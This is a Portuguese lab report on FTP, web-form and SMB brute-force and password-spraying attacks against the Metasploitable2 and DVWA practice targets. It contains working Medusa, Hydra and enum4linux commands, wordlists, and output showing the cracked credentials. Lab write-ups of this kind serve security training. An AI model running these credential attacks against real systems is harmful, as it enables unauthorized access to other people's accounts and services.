# Relatório de Laboratório: Ataques de Força Bruta e Enumeração

## Ambientes Utilizados
* **Metasploitable2** – Versão 2.0.0 ([SourceForge](https://sourceforge.net/projects/metasploitable/files/))
* **DVWA (Damn Vulnerable Web Application)** – Versão 1.0.8 de 2015 ([100SECURITY](https://www.100security.com.br/dvwa))

---

## 1. FTP Brute Force

### Criação das Wordlists
* **Lista de usuários possíveis:**
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

* **Lista de senhas possíveis:**
```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

### Execução do Ataque (Medusa)
```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

---

## 2. Força Bruta em Formulários de Login Web com Hydra

### Linha de Comando
```bash
hydra -L users.txt -P pass.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

### Retorno / Resultado
```text
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-08 18:03:18
[DATA] max 16 tasks per 1 server, overall 16 tasks, 16 login tries (l:4/p:4), ~1 try per task
[DATA] attacking http-post-form://192.168.56.102:80/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed[http-post-form] host: 192.168.56.102   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-08 18:03:20
```

* **Usuário/Login:** `admin`
* **Senha/Password:** `password`

---

## 3. Ataque em Cadeia: Enumeração SMB e Password Spraying

### Enumeração
```bash
enum4linux -a 192.168.56.102 | tee enum4_output.txt
less enum4_output.txt
```

### Criação das Listas
* **Lista de usuários SMB:**
```bash
echo -e "user\msfadmin\nservice" > smb_users.txt
```

* **Lista de senhas SMB:**
```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

### Ataque SMB com Medusa
```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t2 -T 50
```

### Retorno
```text
2026-12-08 18:47:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: user\msfadmin (1 of 2, 0 complete) Password: password (1 of 4 complete)
2026-12-08 18:47:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: user\msfadmin (1 of 2, 0 complete) Password: 123456 (2 of 4 complete)
2026-12-08 18:47:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: user\msfadmin (1 of 2, 0 complete) Password: Welcome123 (3 of 4 complete)
2026-12-08 18:47:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: user\msfadmin (1 of 2, 1 complete) Password: msfadmin (4 of 4 complete)
2026-12-08 18:47:49 ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: user\msfadmin Password: msfadmin [SUCCESS (ADMIN\$ - Access Allowed)]
2026-12-08 18:47:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (2 of 2, 2 complete) Password: password (1 of 4 complete)
2026-12-08 18:47:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (2 of 2, 2 complete) Password: 123456 (2 of 4 complete)
2026-12-08 18:47:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (2 of 2, 2 complete) Password: Welcome123 (3 of 4 complete)
2026-12-08 18:47:49 ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 (1 of 1, 0 complete) User: service (2 of 2, 3 complete) Password: msfadmin (4 of 4 complete)
```

* **Usuário:** `user\msfadmin`
* **Senha:** `msfadmin`

### Teste de Acesso
```bash
smbclient -L //192.168.56.102 -U msfadmin
```
